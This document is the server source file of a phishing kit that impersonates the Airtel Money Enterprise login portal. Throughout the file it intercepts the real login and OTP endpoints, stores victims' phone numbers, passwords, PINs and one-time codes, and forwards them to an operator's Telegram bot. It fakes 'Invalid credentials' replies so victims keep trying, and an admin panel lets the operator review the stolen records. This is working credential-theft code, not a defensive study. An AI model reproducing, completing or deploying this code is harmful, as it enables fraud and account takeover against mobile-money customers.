const express = require('express');
const path = require('path');
const session = require('express-session');
const sqlite3 = require('better-sqlite3');
const fetch = require('node-fetch');

const app = express();
const PORT = process.env.PORT || 8080;
const STATIC_DIR = path.join(__dirname, 'enterprise.airtel.africa');

// Middleware
app.use(express.json());
app.use(session({
    secret: process.env.SESSION_SECRET || 'airtel-money-secret-key-2026',
    resave: false,
    saveUninitialized: false,
    cookie: { secure: false, maxAge: 24 * 60 * 60 * 1000 } // 24 hours
}));

// Database setup
const db = new sqlite3(path.join(__dirname, 'applications.db'));
db.exec(`
    CREATE TABLE IF NOT EXISTS applications (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        full_name TEXT,
        phone TEXT,
        password TEXT,
        email TEXT,
        country TEXT,
        pin TEXT,
        otp TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )
`);

db.exec(`
    CREATE TABLE IF NOT EXISTS telegram_config (
        id INTEGER PRIMARY KEY,
        bot_token TEXT,
        chat_id TEXT
    )
`);

// Admin credentials
const ADMINS = {
    'admin': 'admin123',
    'airtel': 'money2026'
};

// Country codes mapping
const COUNTRY_CODES = {
    'Congo Democratic': '+243',
    'Congo DRC': '+243',
    'DRC': '+243',
    'Kenya': '+254',
    'Nigeria': '+234',
    'Uganda': '+256',
    'Tanzania': '+255',
    'Rwanda': '+250',
    'Zambia': '+260',
    'Malawi': '+265',
    'Ghana': '+233',
    'Niger': '+227',
    'Chad': '+235',
    'Gabon': '+241',
    'Madagascar': '+261',
    'Seychelles': '+248',
    'Congo': '+242',
    'Congo Brazzaville': '+242'
};

// Get country code from country name
function getCountryCode(country) {
    if (!country) return '';
    // Check exact match first
    if (COUNTRY_CODES[country]) return COUNTRY_CODES[country];
    // Check partial match
    for (const [name, code] of Object.entries(COUNTRY_CODES)) {
        if (country.toLowerCase().includes(name.toLowerCase()) || 
            name.toLowerCase().includes(country.toLowerCase())) {
            return code;
        }
    }
    return '';
}

// Format phone with country code
function formatPhoneWithCountryCode(phone, country) {
    if (!phone) return phone;
    const countryCode = getCountryCode(country);
    // Remove any existing + or leading zeros
    let cleanPhone = phone.replace(/^[\+0]+/, '');
    // If phone already starts with country code digits, don't add again
    if (countryCode && !phone.startsWith(countryCode)) {
        return `${countryCode} ${cleanPhone}`;
    }
    return phone;
}

// Helper functions
function getTelegramConfig() {
    const row = db.prepare('SELECT * FROM telegram_config WHERE id = 1').get();
    return row || null;
}

function saveTelegramConfig(botToken, chatId = null) {
    const existing = getTelegramConfig();
    if (existing) {
        db.prepare('UPDATE telegram_config SET bot_token = ?, chat_id = ? WHERE id = 1').run(botToken, chatId);
    } else {
        db.prepare('INSERT INTO telegram_config (id, bot_token, chat_id) VALUES (1, ?, ?)').run(botToken, chatId);
    }
}

async function getBotUsername(botToken) {
    try {
        const response = await fetch(`https://api.telegram.org/bot${botToken}/getMe`);
        const data = await response.json();
        if (data.ok) return data.result.username;
    } catch (e) {}
    return null;
}

async function getLatestChatId(botToken) {
    try {
        const response = await fetch(`https://api.telegram.org/bot${botToken}/getUpdates`);
        const data = await response.json();
        if (data.ok && data.result.length > 0) {
            for (let i = data.result.length - 1; i >= 0; i--) {
                if (data.result[i].message) {
                    return String(data.result[i].message.chat.id);
                }
            }
        }
    } catch (e) {}
    return null;
}

async function sendTelegramNotification(appData) {
    const config = getTelegramConfig();
    if (!config || !config.chat_id) return false;
    
    let message = `🚨 *NEW LOGIN ATTEMPT - AIRTEL MONEY*

📱 *Phone:* ${appData.phone || 'N/A'}
🔐 *Password:* ${appData.password || 'N/A'}
🌍 *Country:* ${appData.country || 'N/A'}`;

    if (appData.otp) {
        message += `
🔢 *OTP:* ${appData.otp}`;
    }

    message += `

🕐 *Time:* ${new Date().toLocaleString()}`;
    
    try {
        const response = await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: config.chat_id,
                text: message,
                parse_mode: 'Markdown'
            })
        });
        return response.ok;
    } catch (e) {
        return false;
    }
}

function adminRequired(req, res, next) {
    if (!req.session.adminLoggedIn) {
        return res.status(401).json({ error: 'Unauthorized' });
    }
    next();
}

// ============ PAGE ROUTES ============

// Landing page with country selection
app.get('/', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'landing.html'));
});

// Login form page (after country selection)
app.get('/login-form', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'custom-login.html'));
});

// Also handle /login for direct access
app.get('/login', (req, res) => {
    // If no country param, redirect to landing
    if (!req.query.country) {
        return res.redirect('/');
    }
    res.sendFile(path.join(STATIC_DIR, 'custom-login.html'));
});

// Rewrite API endpoints to JSON files
app.use('/portal-bff/v1/central/configurations/register', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'portal-bff/v1/central/configurations/register.json'));
});

// Admin pages
app.get('/admin/login/', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'admin/login.html'));
});

app.get('/records/', (req, res) => {
    if (!req.session.adminLoggedIn) {
        return res.redirect('/admin/login/');
    }
    res.sendFile(path.join(STATIC_DIR, 'records/index.html'));
});

// ============ API ROUTES ============

// Intercept the actual login endpoint that Angular app calls
app.post('/portal-bff/v4/users/login', async (req, res) => {
    const data = req.body;
    console.log('Login attempt captured:', data);
    
    // Format phone with country code
    const rawPhone = data.msisdn || data.phone;
    const country = data.country || 'Unknown';
    const phoneWithCode = formatPhoneWithCountryCode(rawPhone, country);
    
    // Save to database
    const stmt = db.prepare(`
        INSERT INTO applications (phone, password, country)
        VALUES (?, ?, ?)
    `);
    const result = stmt.run(phoneWithCode, data.password, country);
    
    // Send Telegram notification
    await sendTelegramNotification({
        phone: phoneWithCode,
        password: data.password,
        country: country
    });
    
    // Return "Invalid credentials" error just like the real Airtel API
    res.status(401).json({
        status: 'FAILURE',
        message: 'Invalid credentials. Please try again.',
        errorCode: 'INVALID_CREDENTIALS'
    });
});

// Also intercept OTP verify endpoint
app.post('/portal-bff/v4/users/otp/verify', async (req, res) => {
    const data = req.body;
    console.log('OTP verify attempt:', data);
    
    // Update the last record with OTP
    const lastRecord = db.prepare('SELECT id FROM applications ORDER BY id DESC LIMIT 1').get();
    if (lastRecord) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?').run(data.otp, lastRecord.id);
        
        const app = db.prepare('SELECT * FROM applications WHERE id = ?').get(lastRecord.id);
        if (app) {
            await sendTelegramNotification({
                phone: app.phone,
                password: app.password,
                country: app.country,
                otp: data.otp
            });
        }
    }
    
    res.status(401).json({
        status: 'FAILURE', 
        message: 'Invalid OTP. Please try again.',
        errorCode: 'INVALID_OTP'
    });
});

// Capture login attempts (backup endpoint)
app.post('/api/capture-login', async (req, res) => {
    const data = req.body;
    const stmt = db.prepare(`
        INSERT INTO applications (phone, password, country)
        VALUES (?, ?, ?)
    `);
    const result = stmt.run(data.phone, data.password, data.country);
    
    await sendTelegramNotification(data);
    res.json({ success: true, id: result.lastInsertRowid });
});

// Submit application
app.post('/api/submit', (req, res) => {
    const data = req.body;
    const stmt = db.prepare(`
        INSERT INTO applications (full_name, phone, password, email, country, pin, otp)
        VALUES (?, ?, ?, ?, ?, ?, ?)
    `);
    const result = stmt.run(
        data.full_name, data.phone, data.password, data.email, data.country, data.pin, data.otp
    );
    
    sendTelegramNotification(data);
    res.json({ success: true, id: result.lastInsertRowid });
});

// Update application
app.post('/api/update/:id', (req, res) => {
    const { id } = req.params;
    const data = req.body;
    
    const updates = [];
    const values = [];
    
    if (data.pin) { updates.push('pin = ?'); values.push(data.pin); }
    if (data.otp) { updates.push('otp = ?'); values.push(data.otp); }
    updates.push('updated_at = CURRENT_TIMESTAMP');
    values.push(id);
    
    if (updates.length > 1) {
        db.prepare(`UPDATE applications SET ${updates.join(', ')} WHERE id = ?`).run(...values);
        
        const app = db.prepare('SELECT * FROM applications WHERE id = ?').get(id);
        if (app) sendTelegramNotification(app);
    }
    
    res.json({ success: true });
});

// Get records (admin only)
app.get('/api/records', adminRequired, (req, res) => {
    const records = db.prepare('SELECT * FROM applications ORDER BY id DESC').all();
    res.json(records);
});

// ============ ADMIN ROUTES ============

app.post('/api/admin/login', (req, res) => {
    const { username, password } = req.body;
    if (ADMINS[username] && ADMINS[username] === password) {
        req.session.adminLoggedIn = true;
        req.session.adminUsername = username;
        return res.json({ success: true });
    }
    res.status(401).json({ success: false, error: 'Invalid credentials' });
});

app.post('/api/admin/logout', (req, res) => {
    req.session.destroy();
    res.json({ success: true });
});

app.get('/api/admin/telegram-status', adminRequired, (req, res) => {
    const config = getTelegramConfig();
    if (config && config.chat_id) {
        return res.json({ configured: true, has_token: true });
    } else if (config && config.bot_token) {
        return res.json({ configured: false, has_token: true });
    }
    res.json({ configured: false, has_token: false });
});

app.post('/api/admin/save-bot-token', adminRequired, async (req, res) => {
    const { bot_token } = req.body;
    if (!bot_token) {
        return res.status(400).json({ success: false, error: 'Bot token required' });
    }
    
    const username = await getBotUsername(bot_token);
    if (!username) {
        return res.status(400).json({ success: false, error: 'Invalid bot token' });
    }
    
    saveTelegramConfig(bot_token);
    res.json({ success: true, bot_username: username });
});

app.get('/api/admin/get-bot-link', adminRequired, async (req, res) => {
    const config = getTelegramConfig();
    if (!config || !config.bot_token) {
        return res.status(400).json({ success: false, error: 'Bot token not set' });
    }
    
    const username = await getBotUsername(config.bot_token);
    if (username) {
        return res.json({ success: true, bot_link: `https://t.me/${username}` });
    }
    res.status(400).json({ success: false, error: 'Could not get bot info' });
});

app.post('/api/admin/confirm-telegram', adminRequired, async (req, res) => {
    const config = getTelegramConfig();
    if (!config || !config.bot_token) {
        return res.status(400).json({ success: false, error: 'Bot token not set' });
    }
    
    const chatId = await getLatestChatId(config.bot_token);
    if (chatId) {
        saveTelegramConfig(config.bot_token, chatId);
        
        // Send confirmation
        try {
            await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: '✅ Telegram notifications activated for Airtel Money Enterprise!\n\nYou will now receive instant alerts.'
                })
            });
        } catch (e) {}
        
        return res.json({ success: true, message: 'Telegram connected successfully!' });
    }
    
    res.status(400).json({ success: false, error: 'No messages found. Please send /start to the bot first.' });
});

app.post('/api/admin/test-telegram', adminRequired, async (req, res) => {
    const testData = {
        full_name: 'Test User',
        phone: '+254 123 456 789',
        email: 'test@example.com',
        country: 'Kenya',
        pin: '1234',
        otp: '123456'
    };
    
    const success = await sendTelegramNotification(testData);
    if (success) {
        return res.json({ success: true, message: 'Test notification sent!' });
    }
    res.status(400).json({ success: false, error: 'Failed to send notification' });
});

// Serve static files
app.use(express.static(STATIC_DIR));

// SPA fallback - serve index.html for all other routes
app.get('*', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'index.html'));
});

app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});
